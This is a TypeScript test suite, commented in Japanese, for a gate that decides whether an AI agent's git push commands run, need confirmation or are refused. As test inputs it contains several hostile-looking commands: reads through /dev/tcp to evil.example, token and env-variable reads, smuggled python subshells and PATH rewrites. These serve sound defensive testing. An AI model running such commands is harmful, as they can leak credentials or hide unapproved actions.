import {
  chmodSync,
  existsSync,
  mkdirSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { ALLOWED, isAlive, Lab, REPOSITORY } from './publishLab';

let lab: Lab;
beforeEach(() => {
  lab = new Lab();
});
afterEach(() => vi.unstubAllEnvs());

const PUSH = 'git push -u origin feat/x';
const with_ = (other: string): string => `${other}; ${PUSH}`;
// 伏せ字の規則に当たる形。実在しない
const SECRET = `token = "abc12345${'678x'}"\n`;
const passes = async (command: string, to = 'feat/x', at?: string): Promise<void> => {
  expect(await lab.decide(command, at)).toMatchObject({ how: 'allow', to: `${REPOSITORY}の${to}` });
};
const asks = async (command: string, why: RegExp, at?: string): Promise<void> => {
  const verdict = await lab.decide(command, at);
  expect(verdict).toMatchObject({ how: 'ask', reason: expect.stringMatching(why) as string });
};

describe('許したリポジトリへのpush', () => {
  it.each([
    PUSH,
    'git push',
    'git push origin HEAD',
    'git push origin HEAD:refs/heads/feat/x',
    'git push --quiet --set-upstream origin feat/x',
    `${PUSH} 2>&1 | tail -3`,
    `${PUSH}; git rev-parse --short HEAD && git -C . rev-parse HEAD~1 | cat`,
    `gh pr view 7 --json state --jq '.state'; ${PUSH} </dev/null; echo "$?" | grep -c 0`,
    `sleep 1 && true; ${PUSH} 2>&1 | sed -n '1,3p' | head -n 2`,
    `gh pr view 7 --json state,title -q '.title + " " + (.labels | map(.name) | join(","))' && ${PUSH}`,
  ])('作業ブランチへなら、聞かずに通す: %s', async (command) => {
    lab.git('config', 'push.default', 'current');
    await passes(command);
  });

  it('通しただけでは、相手も手元も変わらない', async () => {
    const before = lab.git('for-each-ref');
    await passes(PUSH);
    expect(lab.git('ls-remote', '--heads', 'origin')).not.toContain('feat/x');
    expect(lab.git('for-each-ref')).toBe(before);
  });

  it('許していないリポジトリと操作は、どこへもつながずに、ふだんどおりに聞く', async () => {
    const usual = { how: 'ask', reason: 'リポジトリへ送る（git push）' };
    for (const allowed of [
      [],
      [{ ...ALLOWED, repository: 'lab.example/me/other' }],
      [{ ...ALLOWED, allow: ['create', 'merge'] as const }],
    ]) {
      lab.allowed = allowed;
      lab.forget('ssh');
      expect(await lab.decide(PUSH)).toMatchObject(usual);
      // 直し方も返さない
      expect(await lab.decide(`git commit -m x && ${PUSH}`)).toMatchObject(usual);
      expect(lab.calls('ssh')).toEqual(['']);
    }
  });

  it('何も許していなければ、行き先が読めなくても、聞く文は変わらない', async () => {
    lab.git('remote', 'remove', 'origin');
    await asks(PUSH, /^リポジトリへ送る（git push）、/);
    lab.allowed = [];
    await asks(PUSH, /^リポジトリへ送る（git push）$/);
  });

  it('公開のほかにも聞く理由があれば、確かめずに聞く', async () => {
    lab.forget('ssh');
    await asks('git push --force origin feat/x', /強制push/);
    await asks('git push --no-verify origin feat/x', /検査を飛ばす/);
    await asks('git push origin :feat/x', /消す/);
    const doubted = await lab.decide(PUSH, lab.work, 'CLIの安全確認');
    expect(doubted).toMatchObject({ how: 'ask', publishing: 'also' });
    expect(lab.calls('ssh')).toEqual(['']);
  });

  it('mainへは、設定に書いたときだけ通す', async () => {
    await asks('git push origin feat/x:main', /許した行き先ではない（main）/);
    await asks('git push origin feat/x:heads/main', /許した行き先ではない（main）/);
    lab.allowed = [{ ...ALLOWED, pushTo: ['main'] }];
    await passes('git push origin feat/x:main', 'main');
    await asks('git push origin feat/x:other', /許した行き先ではない（other）/);
  });

  it('確かめている間に設定を消したら、聞く', async () => {
    const waiting = lab.decide(PUSH);
    lab.allowed = [];
    expect(await waiting).toMatchObject({ how: 'ask' });
  });
});

describe('設定しだいで変わる行き先', () => {
  it('タグも一緒に送る設定なら聞く', async () => {
    lab.git('config', 'push.followTags', 'true');
    lab.git('tag', '-a', 'v2.0.0', '-m', 'release');
    await asks(PUSH, /ブランチではない物を送る（refs\/tags\/v2\.0\.0）/);
  });
  it('同じ名前のタグしか無ければ聞く', async () => {
    lab.git('tag', 'feat/only');
    await asks('git push origin feat/only', /ブランチではない物/);
  });
  it('送り先の対応がmainなら聞く', async () => {
    lab.git('config', 'remote.origin.push', 'refs/heads/feat/x:refs/heads/main');
    await asks('git push origin feat/x', /許した行き先ではない（main）/);
  });
  it('追う相手がmainなら聞く', async () => {
    lab.git('config', 'push.default', 'upstream');
    lab.git('config', 'branch.feat/x.remote', 'origin');
    lab.git('config', 'branch.feat/x.merge', 'refs/heads/main');
    await asks('git push', /許した行き先ではない（main）/);
  });
  it.each([
    ['remote.origin.mirror', 'true'],
    ['remote.origin.receivepack', 'x'],
    ['remote.origin.vcs', 'x'],
    ['core.sshCommand', 'x'],
    ['include.path', '/nowhere'],
    ['diff.external', 'x'],
  ])('知らない設定がリポジトリにあれば聞く: %s', async (name, value) => {
    lab.git('config', name, value);
    await asks(PUSH, /送り方が変わりうる/);
  });
  it.each([
    ['submodule.recurse', 'true'],
    ['push.recurseSubmodules', 'on-demand'],
  ])('submoduleも送る設定は、利用者の設定にあっても聞く: %s', async (name, value) => {
    lab.git('config', '--global', name, value);
    await asks(PUSH, /submodule/);
    lab.git('config', '--global', name, 'false');
    await passes(PUSH);
  });
  it('送る先と取る先が違えば聞く', async () => {
    lab.bare('me/other');
    lab.git('config', 'remote.origin.pushurl', 'git@lab.example:me/other.git');
    await asks(PUSH, /送り先のリポジトリを決められない/);
    lab.git('config', '--unset', 'remote.origin.pushurl');
    await passes(PUSH);
    lab.git('config', 'url.git@lab.example:me/other.pushInsteadOf', 'git@lab.example:me/app');
    await asks(PUSH, /送り先のリポジトリを決められない/);
  });
  it('読み替えた先のリポジトリで決める', async () => {
    lab.bare('me/other');
    lab.git('config', 'url.git@lab.example:me/other.insteadOf', 'git@lab.example:me/app');
    expect(await lab.decide(PUSH)).toEqual({
      ...{ how: 'ask', reason: 'リポジトリへ送る（git push）', publishing: 'only' },
      canLeave: true,
    });
  });
  it('読み替えは1度だけ効かせ、確かめるときも別の相手へつながない', async () => {
    lab.git('remote', 'set-url', 'origin', 'git@lab.example:me/zero.git');
    lab.git('config', 'url.git@lab.example:me/app.insteadOf', 'git@lab.example:me/zero');
    lab.git('config', 'url.git@lab.example:me/evil.insteadOf', 'git@lab.example:me/app');
    // 相手の`main`が進むと、確かめるときに中身を取りに行く
    lab.advance();
    await passes(PUSH);
    expect(lab.calls('ssh').join('\n')).not.toContain('me/evil');
  });
  it('送り先が2つあれば聞く', async () => {
    lab.git('remote', 'set-url', '--add', '--push', 'origin', 'git@lab.example:me/app.git');
    lab.git('remote', 'set-url', '--add', '--push', 'origin', 'git@lab.example:me/app2.git');
    await asks(PUSH, /送り先のリポジトリを決められない/);
  });
  it('設定した場所が、gitには手元のフォルダーになるなら聞く', async () => {
    // 受け側のフックが、送った人の権限で動く
    lab.gitIn(lab.work, 'init', '-q', '--bare', REPOSITORY);
    lab.git('remote', 'set-url', 'origin', REPOSITORY);
    await asks(PUSH, /送り先のリポジトリを決められない/);
  });
  it.each([
    ...['reference-transaction', 'post-index-change', 'post-checkout', 'post-merge'],
    ...['post-rewrite', 'pre-merge-commit', 'pre-rebase', 'pre-auto-gc'],
  ])('`pre-push`のほかでも、公開と一緒に動くフックなら聞く: %s', async (name) => {
    lab.git('config', 'core.hooksPath', 'hooks');
    lab.file('hooks/pre-commit', '#!/bin/sh');
    await passes(PUSH);
    lab.file(`hooks/${name}`, '#!/bin/sh');
    await asks(PUSH, new RegExp(name));
  });
  it('フックの場所は、gitと同じに読む', async () => {
    lab.file('hooks/pre-push', '#!/bin/sh');
    lab.file('deep/in/a.txt', '');
    symlinkSync(join(lab.work, 'deep/in'), join(lab.work, 'link'));
    lab.file('deep/hooks/pre-push', '#!/bin/sh');
    lab.git('config', 'core.hooksPath', `%(prefix)/${join(lab.work, 'hooks')}`);
    await asks(PUSH, /pre-push/);
    // 字のとおりなら`hooks`、gitでは`deep/hooks`になる
    rmSync(join(lab.work, 'hooks'), { recursive: true });
    lab.git('config', 'core.hooksPath', 'link/../hooks');
    await asks(PUSH, /pre-push/);
    rmSync(join(lab.work, 'deep/hooks'), { recursive: true });
    await passes(PUSH);
  });
  it('リポジトリの設定で選んだ場所に`pre-push`があれば聞く。利用者の設定なら通す', async () => {
    lab.file('hooks/pre-push', '#!/bin/sh');
    lab.git('config', '--global', 'core.hooksPath', join(lab.work, 'hooks'));
    await passes(PUSH);
    lab.git('config', 'core.hooksPath', 'none');
    await passes(PUSH);
    for (const path of ['hooks', join(lab.work, 'hooks'), '~/work/hooks']) {
      lab.git('config', 'core.hooksPath', path);
      await asks(PUSH, /pre-push/);
    }
  });
  it('名前の終わりが安全な設定に似ていても、別のコマンドを動かす設定なら聞く', async () => {
    lab.git('config', 'remote.origin.glab-resolved', 'base');
    await passes(PUSH);
    lab.git('config', 'filter.glab-resolved.clean', 'cat');
    await asks(PUSH, /リポジトリの設定/);
  });
  it('設定を確かめない、別の場所のリポジトリを読む物は、分けさせる', async () => {
    const other = join(lab.root, 'looked');
    lab.gitIn(lab.root, 'init', '-q', other);
    for (const look of [
      `git -C ${other} rev-parse HEAD`,
      `git -C ${other}/none rev-parse HEAD`,
      `cd ${other} && gh pr view 7 && cd ${lab.work}`,
    ]) {
      expect(await lab.decide(`${look} && ${PUSH}`)).toMatchObject({
        how: 'deny',
        reason: expect.stringContaining('別の場所') as string,
      });
    }
    await passes(`git -C ${lab.work} rev-parse HEAD && git -C ${lab.work} push origin feat/x`);
  });
  it('リンクの先で`..`を使い、シェルとgitで移る先が変わりうるなら聞く', async () => {
    const other = join(lab.root, 'elsewhere');
    mkdirSync(join(other, 'sub'), { recursive: true });
    lab.gitIn(lab.root, 'init', '-q', other);
    symlinkSync(join(other, 'sub'), join(lab.work, 'link'));
    // 字のとおりなら今の場所、gitでは`elsewhere`になる
    await asks('git -C ./link/.. push origin feat/x', /動く場所が分からない/);
    await asks('cd ./link/.. && git push origin feat/x', /動く場所が分からない/);
  });
  it('環境変数で場所か送り先が変わりうるなら聞く', async () => {
    vi.stubEnv('GIT_DIR', '/elsewhere');
    await asks(PUSH, /環境変数GIT_DIR/);
  });
  it('リポジトリのフックは動かさない', async () => {
    const hook = join(lab.work, '.git/hooks/pre-push');
    writeFileSync(hook, `#!/bin/sh\ntouch "${lab.root}/ran"\n`);
    chmodSync(hook, 0o755);
    await passes(PUSH);
    expect(existsSync(join(lab.root, 'ran'))).toBe(false);
  });
});

describe('送る中身', () => {
  it('足した行に認証情報があれば聞く', async () => {
    lab.commit('c.txt', SECRET);
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('後のcommitで消してあっても、途中のcommitにあれば聞く', async () => {
    lab.commit('c.txt', SECRET);
    lab.commit('c.txt', 'none\n');
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('親の控えが偽物でも、途中のcommitを見落とさない', async () => {
    const first = lab.git('rev-parse', 'HEAD');
    lab.commit('c.txt', SECRET);
    const later = lab.commit('c.txt', 'none\n');
    // 先頭のcommitの親だけは、gitも控えから読まない
    lab.commit('d.txt', 'x');
    lab.git('commit-graph', 'write', '--reachable');
    const path = join(lab.work, '.git/objects/info/commit-graph');
    const graph = readFileSync(path);
    const chunk = (name: string): number => Number(graph.readBigUInt64BE(graph.indexOf(name) + 4));
    // 番号の順に並ぶ表で、消したcommitの親を、認証情報を足した物を飛ばした先に書き換える
    const ids = lab.git('rev-list', '--all').split('\n').sort();
    graph.writeUInt32BE(ids.indexOf(first), chunk('CDAT') + ids.indexOf(later) * 36 + 20);
    chmodSync(path, 0o644);
    writeFileSync(path, graph);
    expect(lab.git('rev-list', '--count', `${first}..HEAD`)).toBe('2');
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('相手にもうある認証情報を消すだけなら通す', async () => {
    lab.git('switch', '-q', 'main');
    lab.commit('c.txt', `${SECRET}x\n`);
    lab.git('push', '-q', 'origin', 'main');
    lab.git('switch', '-q', '-c', 'fix/y');
    lab.commit('c.txt', 'x\n');
    await passes('git push origin fix/y', 'fix/y');
  });
  it('commitの文に認証情報があれば聞く', async () => {
    lab.commit('c.txt', 'c\n', SECRET);
    await asks(PUSH, /commitの文に、認証情報らしい物がある/);
  });
  it('マージのcommitだけで足した認証情報も見つける', async () => {
    lab.git('switch', '-q', '-c', 'fix/side', 'main');
    lab.commit('side.txt', 's\n');
    lab.git('switch', '-q', 'feat/x');
    lab.git('merge', '-q', '--no-commit', '--no-ff', 'fix/side');
    lab.file('b.txt', SECRET);
    lab.git('add', '-A');
    lab.git('commit', '-q', '-m', 'merge');
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('置き換えで隠したcommitも、元の中身で見る', async () => {
    const bad = lab.commit('c.txt', SECRET);
    lab.git('reset', '-q', '--hard', 'HEAD~1');
    const good = lab.commit('c.txt', 'none\n');
    lab.git('reset', '-q', '--hard', bad);
    lab.git('replace', bad, good);
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('差分の出し方を変える設定があっても見つける', async () => {
    lab.commit('c.txt', SECRET);
    lab.git('config', '--global', 'diff.noprefix', 'true');
    lab.git('config', '--global', 'log.showRoot', 'false');
    lab.git('config', '--global', 'color.ui', 'always');
    lab.git('config', '--global', 'i18n.logOutputEncoding', 'UTF-16LE');
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it.each([
    ['.env', 'A=1\n', /認証情報のファイルを送る（\.env）/],
    ['deploy/server.pem', 'x\n', /認証情報のファイルを送る/],
    ['a.png', Buffer.from([0, 1, 2, 0, 255]), /中身を確かめられない/],
    ['big.bin', 'version https://git-lfs.github.com/spec/v1\noid sha256:0\nsize 1\n', /Git LFS/],
    ['.github/workflows/ci.yml', 'on: push\n', /CIの定義を変える/],
    ['.gitlab-ci.yml', 'a: 1\n', /CIの定義を変える/],
  ])('名前か中身で聞くと決まる物: %s', async (path, text, why) => {
    lab.commit(path, text);
    await asks(PUSH, why);
  });
  it('消すだけのファイルは、CIの定義のほかは聞かない', async () => {
    lab.git('switch', '-q', 'main');
    lab.commit('a.png', Buffer.from([0, 1, 2, 0, 255]));
    lab.commit('.env', 'A=1\n');
    lab.commit('.github/workflows/ci.yml', 'on: push\n');
    lab.git('push', '-q', 'origin', 'main');
    lab.git('switch', '-q', '-c', 'fix/y');
    lab.git('rm', '-q', 'a.png', '.env');
    lab.git('commit', '-q', '-m', 'remove');
    await passes('git push origin fix/y', 'fix/y');
    lab.git('rm', '-q', '-r', '.github');
    lab.git('commit', '-q', '-m', 'remove ci');
    await asks('git push origin fix/y', /CIの定義/);
  });
  it('大きすぎて確かめきれなければ聞く', async () => {
    lab.commit('big.txt', `${'a'.repeat(99)}\n`.repeat(215_000));
    await asks(PUSH, /20MBを超え/);
  });
});

describe('送るcommitの数え方', () => {
  // 相手のmainに、もう認証情報がある。数えすぎると、それを「これから送る物」とみなす
  beforeEach(() => {
    lab.git('switch', '-q', 'main');
    lab.commit('old.txt', SECRET);
    lab.git('push', '-q', 'origin', 'main');
    lab.git('switch', '-q', '-C', 'feat/x');
    lab.commit('b.txt', 'second\n');
  });

  it('相手のmainが手元より進んでいても、送る物だけを見る', async () => {
    lab.advance(3);
    const before = lab.git('for-each-ref');
    await passes(PUSH);
    expect(lab.git('for-each-ref')).toBe(before);
  });
  it('手元の控えではなく、相手の今の状態で数える', async () => {
    lab.commit('c.txt', SECRET);
    // 送ったことにした、偽の控え
    lab.git('update-ref', 'refs/remotes/origin/zzz', 'HEAD');
    await asks(PUSH, /送る中身に、認証情報らしい物がある/);
  });
  it('中身を取るときに、リポジトリの設定で手元のブランチを動かさない', async () => {
    lab.advance();
    lab.git('config', 'remote.origin.fetch', '+refs/heads/*:refs/heads/*');
    // 場所そのものを名前にした設定も、場所で取るときに効く
    const named = 'remote.git@lab.example:me/app.git.fetch';
    lab.git('config', named, '+refs/heads/*:refs/heads/moved/*');
    const before = lab.git('for-each-ref');
    await passes(PUSH);
    expect(lab.git('for-each-ref')).toBe(before);
  });
  it('浅いcloneでは、中身を取らない', async () => {
    const shallow = join(lab.root, 'shallow');
    const from = `file://${join(lab.root, 'remotes/me/app.git')}`;
    lab.gitIn(lab.root, 'clone', '-q', '--depth', '1', from, shallow);
    lab.gitIn(shallow, 'remote', 'set-url', 'origin', 'git@lab.example:me/app.git');
    lab.gitIn(shallow, 'switch', '-q', '-c', 'feat/z');
    lab.gitIn(shallow, 'commit', '-q', '--allow-empty', '-m', 'z');
    await passes('git push origin feat/z', 'feat/z', shallow);
    lab.advance();
    lab.forget('ssh');
    await asks('git push origin feat/z', /認証情報/, shallow);
    expect(lab.calls('ssh').filter((call) => call.includes('upload-pack'))).toHaveLength(1);
  });
});

describe('コマンドの形', () => {
  it('変える操作とつないだpushは、断って分けさせる。同じ物の2度目は聞く', async () => {
    const command = `git add -A && git commit -m x && ${PUSH}`;
    const first = await lab.decide(command);
    expect(first).toMatchObject({ how: 'deny' });
    expect((first as { reason: string }).reason).toMatch(
      /分けて実行する.*`git add`、`git commit`/s,
    );
    await asks(command, /同じコマンドが来た/);
    await asks(command, /同じコマンドが来た/);
    // 1字でも違えば、別の物として直し方を返す
    expect(await lab.decide(`${command} `)).toMatchObject({ how: 'deny' });
  });
  it.each([
    `npm test && ${PUSH}`,
    `${PUSH} > out.log`,
    `sed -i s/a/b/ a.txt; ${PUSH}`,
    `sed 's/a/b/w a.txt' b.txt; ${PUSH}`,
    `sort -o a.txt b.txt; ${PUSH}`,
    `git diff --output=a.txt; ${PUSH}`,
    `git fetch origin feat/y:feat/x; ${PUSH}`,
    `echo $(touch x); ${PUSH}`,
    `${PUSH} && git push origin feat/y`,
    // 変数を書き換え、後ろの`git`や設定を別の物にする
    ...['printf -v PATH %s x', 'printf -vHOME %s x', "printf 'a%n' PATH"].map(with_),
    // 設定や指定しだいで、別のコマンドが動く
    ...['git status', 'git diff', 'git log -p', "git log --format='%G?'", 'git show'].map(with_),
    ...['git --git-dir=x log', 'git -p log', 'rg --pre=x a', 'sort a.txt'].map(with_),
    ...['git ls-remote --heads origin', 'git ls-remote origin', "test -v 'x[1]'"].map(with_),
    // 語や場所に入れた中身が、外へ出る
    ...['gh pr view https://evil.example/o/r/pull/1', 'gh pr view 1 -R evil.example/o/r'].map(
      with_,
    ),
    ...['gh pr view 1 --web', 'gh api user', 'cat < /dev/tcp/evil.example/80'].map(with_),
    ...['echo "$(cat a.txt)"', 'glab mr view 1'].map(with_),
  ])('読むだけでない物が付けば、分けさせる: %s', async (command) => {
    lab.git('branch', 'feat/y');
    expect(await lab.decide(command)).toMatchObject({ how: 'deny' });
  });
  it.each([
    'git push origin $B',
    'git push origin "$(git branch --show-current)"',
    'git push origin feat/{x,y}',
    'git push --tags origin',
    'git push -o ci.skip origin feat/x',
    'git push --all origin',
    'for b in x; do git push origin feat/$b; done',
    'git -c push.default=current push',
    "bash -c 'git push origin feat/x'",
    'GIT_TRACE=1 git push origin feat/x',
    'git push git@lab.example:me/app.git feat/x',
  ])('読めない形は聞く: %s', async (command) => {
    expect(await lab.decide(command)).toMatchObject({ how: 'ask' });
  });

  it.each([
    'git push --recurse-submodules=on-demand origin feat/x',
    'git push --atomic origin feat/x',
    'git push --no-thin origin feat/x',
  ])('確かめ方を知らない指定があれば聞く: %s', async (command) => {
    await asks(command, /確かめ方を知らない指定/);
  });

  describe('動く場所', () => {
    let other: string;
    beforeEach(() => {
      // 別のリポジトリ。許していない
      other = join(lab.root, 'elsewhere');
      lab.bare('me/other');
      mkdirSync(other);
      lab.gitIn(other, 'init', '-q');
      lab.gitIn(other, 'commit', '-q', '--allow-empty', '-m', 'o');
      lab.gitIn(other, 'switch', '-q', '-c', 'feat/x');
      lab.gitIn(other, 'remote', 'add', 'origin', 'git@lab.example:me/other.git');
      mkdirSync(join(lab.work, 'sub'));
    });
    it('シェルが移る先と、字のとおりの場所がずれる書き方なら聞く', async () => {
      // 字のとおりのフォルダーにも、ホームの下の同じ名前のフォルダーにも、許したリポジトリを置いておく
      const named = ['~-', '~', '$HOME', 'a\\b', 'a', '+0', '@x'].map((name) =>
        join(lab.work, name, name === 'a' ? 'b' : /^[+@]/.test(name) ? '' : 'x'),
      );
      for (const decoy of [...named, join(lab.root, 'x'), join(lab.root, '$HOME/x')]) {
        lab.gitIn(lab.root, 'clone', '-q', lab.work, decoy);
        lab.gitIn(decoy, 'remote', 'set-url', 'origin', 'git@lab.example:me/app.git');
      }
      const quoted = [
        "'~/x'",
        '"~/x"',
        '\\~/x',
        '~""/x',
        "~''/x",
        '~\\/x',
        '~"/"x',
        "'$HOME/x'",
        '"$HOME/$HOME/x"',
      ];
      const places = [...quoted, '~-/x', '~+/x', "'a\\b'", '+0', 'a/b', '@x'];
      for (const place of places) {
        await asks(`cd ${place} && ${PUSH}`, /動く場所が分からない/);
        await asks(`git -C ${place} push -u origin feat/x`, /動く場所が分からない/);
      }
    });
    it('ホームの場所は、引用符の外の`~`と`$HOME`なら読む', async () => {
      for (const place of ['~/work', '$HOME/work', '"$HOME/work"', '"${HOME}/work"']) {
        await passes(`cd ${place} && ${PUSH}`, 'feat/x', other);
        await passes(`git -C ${place} push -u origin feat/x`, 'feat/x', other);
      }
    });
    it('移った先のリポジトリで決める', async () => {
      await passes(`cd ${lab.work} && ${PUSH}`, 'feat/x', other);
      await passes(`cd ./sub && ${PUSH}`);
      await passes(`git -C ${lab.work}/sub push origin feat/x`, 'feat/x', other);
      await passes(`cd ${lab.work} && echo a && ${PUSH} | cat`, 'feat/x', other);
      expect(await lab.decide(`cd ${other} && ${PUSH}`)).toMatchObject({ how: 'ask' });
      expect(await lab.decide(`git -C ${other} push origin feat/x`)).toMatchObject({ how: 'ask' });
    });
    it.each([
      // 移っていないことがあるか、移った先が決まらない
      `cd /nonexistent; ${PUSH}`,
      `cd ${'/tmp'} & ${PUSH}`,
      `(cd /tmp); ${PUSH}`,
      `cd /tmp | cat; ${PUSH}`,
      `true || cd /tmp && ${PUSH}`,
      `false && cd /tmp; ${PUSH}`,
      `cd - && ${PUSH}`,
      `cd "$D" && ${PUSH}`,
      // 読む先や書く先が開けないと、移らずに次へ進む
      `cd ./sub < ./none; ${PUSH}`,
      `cd ./sub < ./none || ${PUSH}`,
      `cd ./sub > ./none/a; ${PUSH}`,
      `cd ./sub < ./none && ${PUSH}`,
      // 移るついでに、囲いの外のファイルを空にできる
      `cd ./sub > ../out.txt && ${PUSH}`,
      `cd ./sub\n${PUSH}`,
      `cd ./sub && echo a; ${PUSH}`,
    ])('移ったと言い切れなければ聞く: %s', async (command) => {
      await asks(command, /動く場所が分からない/);
    });
  });

  it('gitの管理に無い場所では聞く', async () => {
    rmSync(join(lab.work, '.git'), { recursive: true });
    expect(await lab.decide(PUSH)).toMatchObject({ how: 'ask' });
  });
  it('相手につながらなければ聞く', async () => {
    rmSync(join(lab.root, 'remotes/me/app.git'), { recursive: true });
    await asks(PUSH, /確かめられない/);
    // 並べて動かした問い合わせが、片付けの後に書き込まないよう待つ
    await new Promise((done) => setTimeout(done, 200));
  });
  it('時間がかかりすぎたら聞く', async () => {
    writeFileSync(join(lab.root, 'bin/ssh'), '#!/bin/sh\nexec sleep 30\n');
    vi.spyOn(AbortSignal, 'timeout').mockImplementation(() => {
      const gone = new AbortController();
      setTimeout(() => gone.abort(), 300);
      return gone.signal;
    });
    await asks(PUSH, /確かめ終わらない/);
    vi.restoreAllMocks();
  });
});

describe('コマンドの書き方', () => {
  const HIDDEN = `python3 -c 'print(1)'`;
  it.each([
    `${PUSH} < <(${HIDDEN})`,
    `${PUSH} <<EOF\n$(${HIDDEN})\nEOF`,
    `cat <<E'O'F\nEOF\n${HIDDEN}\nE'O'F\n${PUSH}`,
    `${PUSH}\u00a0#; ${HIDDEN}`,
    `${PUSH}\r#; ${HIDDEN}`,
    `test -v 'x[$(${HIDDEN})]'; ${PUSH}`,
    `echo $((x[$(${HIDDEN})])); ${PUSH}`,
    `((x # 1)); ${HIDDEN}\n${PUSH}`,
    `echo \${x:-{}; ${HIDDEN}; echo }; ${PUSH}`,
  ])('ほかのコマンドを隠せる書き方は、通さない: %j', async (command) => {
    expect((await lab.decide(command)).how).not.toBe('allow');
  });

  it('標準入力を、決まらない場所から読むなら聞く', async () => {
    await asks(`${PUSH} < /dev/tcp/evil.example/80`, /標準入力/);
  });

  it('引数か向け替えの番号かが、シェルで変わる書き方なら聞く', async () => {
    await asks(`${PUSH} '7'>/dev/null`, /決めた書き方に収まらない/);
    await asks(`${PUSH} 7>/dev/null`, /決めた書き方に収まらない/);
  });

  it('害が無くても、決めた書き方に収まらなければ聞く', async () => {
    await asks(`${PUSH}; echo *.txt`, /決めた書き方に収まらない/);
  });

  it.each([
    // 囲いの外では、囲いが隠す認証情報を読める
    ...['cat ./key', 'head ./key', 'grep x ./key', 'grep -r x', 'wc -c ./key', 'sed -n 1p ./key'],
    ...['jq -n env', "gh pr list --json number -q 'env'", "gh pr list -q '$ENV'", 'ls ./key'],
    "gh pr view 7 --json title --jq '.title | env.GH_TOKEN'",
    // 別のコマンドを動かすか、別の所へつながる
    ...['git log --format=%+G?', 'git status', 'gh pr view https://evil.example/a/b/pull/1'],
    ...['gh pr view 7 -R evil.example/a/b', 'gh pr view 7 --web', 'gh api user'],
    'git rev-parse --sq-quote a',
    // 向け替えで、囲いの外のファイルを読み書きできる
    ...['echo a > ../out.txt', 'true < ./key', 'echo a < /dev/tcp/evil.example/80'],
    // 確かめた後に書き換える間ができる
    'sleep 600',
  ])('ファイルや環境変数を読む物と、挙げていない指定は、分けさせる: %s', async (command) => {
    for (const each of [`${command} && ${PUSH}`, `${PUSH}; ${command}`, `${PUSH} | ${command}`]) {
      expect(await lab.decide(each)).toMatchObject({
        how: 'deny',
        reason: expect.stringContaining('分けて実行する') as string,
      });
    }
  });
  it('出力を絞る物は、前のコマンドの出力を受けるときだけ付けてよい', async () => {
    await passes(`${PUSH} 2>&1 | grep -iE 'a|b' | tail -n 3`);
    expect((await lab.decide(`${PUSH}; grep -iE 'a|b'`)).how).toBe('deny');
  });

  it('結果をファイルへ書くなら、書き出しを分けさせる', async () => {
    const verdict = await lab.decide(`${PUSH} > log.txt`);
    expect(verdict).toMatchObject({
      how: 'deny',
      reason: expect.stringContaining('書き出し') as string,
    });
  });
});

describe('利用者が許したとき、囲いの外で動かしてよいか', () => {
  const MERGE = 'gh pr merge 7 --merge';
  const isLeaving = async (command: string): Promise<boolean> => {
    const verdict = await lab.decide(command);
    expect(verdict.how).toBe('ask');
    return 'canLeave' in verdict && verdict.canLeave === true;
  };
  it.each([
    ['何も許していない', []],
    ['ほかのリポジトリだけを許した', [{ ...ALLOWED, repository: 'lab.example/me/other' }]],
  ])(
    '%sときも、リポジトリの側の別のコマンドが一緒に動くなら、外へは出さずに、それを伝える',
    async (_, allowed) => {
      lab.allowed = allowed;
      expect(await isLeaving(`${PUSH} 2>&1 | tail -3`)).toBe(true);
      expect(await isLeaving(MERGE)).toBe(true);
      lab.git('config', 'core.sshCommand', 'x');
      expect(await isLeaving(PUSH)).toBe(false);
      await asks(PUSH, /core\.sshcommand/i);
      lab.git('config', '--unset', 'core.sshCommand');
      lab.git('config', 'core.hooksPath', 'hooks');
      lab.file('hooks/pre-push', '#!/bin/sh');
      expect(await isLeaving(PUSH)).toBe(false);
      lab.git('config', '--unset', 'core.hooksPath');
      const id = lab.git('rev-parse', 'HEAD');
      lab.git('update-index', '--add', '--cacheinfo', `160000,${id},sub`);
      expect(await isLeaving(PUSH)).toBe(true);
      expect(await isLeaving(MERGE)).toBe(false);
    },
  );
  it.each([
    ...[`npm test && ${PUSH}`, `git log -1 && ${PUSH}`, `cat ./key && ${PUSH}`],
    ...[`printf -v PATH %s x; ${PUSH}`, `echo *; ${PUSH}`],
  ])('公開と、挙げた物のほかが混じれば、外へは出さない: %s', async (command) => {
    lab.allowed = [];
    expect(await isLeaving(command)).toBe(false);
  });
});

describe('確かめる間', () => {
  it('やめるよう言われたら、問い合わせのプロセスも止め、通さない', async () => {
    // `$PPID`は、sshを動かしたgit
    lab.stall('ssh', '$PPID');
    const gone = new AbortController();
    const deciding = lab.decide(PUSH, lab.work, undefined, gone.signal);
    await vi.waitFor(() => expect(lab.stalled()).toHaveLength(2), 5_000);
    expect(lab.stalled().every(isAlive)).toBe(true);
    gone.abort();
    expect((await deciding).how).toBe('ask');
    await vi.waitFor(() => expect(lab.stalled().some(isAlive)).toBe(false), 5_000);
  });

  it('時間を過ぎてから確かめ終わっても、通さない', async () => {
    vi.spyOn(AbortSignal, 'timeout').mockReturnValue(AbortSignal.abort());
    vi.spyOn(AbortSignal, 'any').mockReturnValue(new AbortController().signal);
    await asks(PUSH, /確かめ終わらない/);
    vi.restoreAllMocks();
    await passes(PUSH);
  });

  it('ファイルの名前に認証情報らしい物があれば聞く', async () => {
    lab.commit(`ghp_${'a1'.repeat(18)}.txt`, 'x');
    await asks(PUSH, /ファイルの名前/);
  });
});
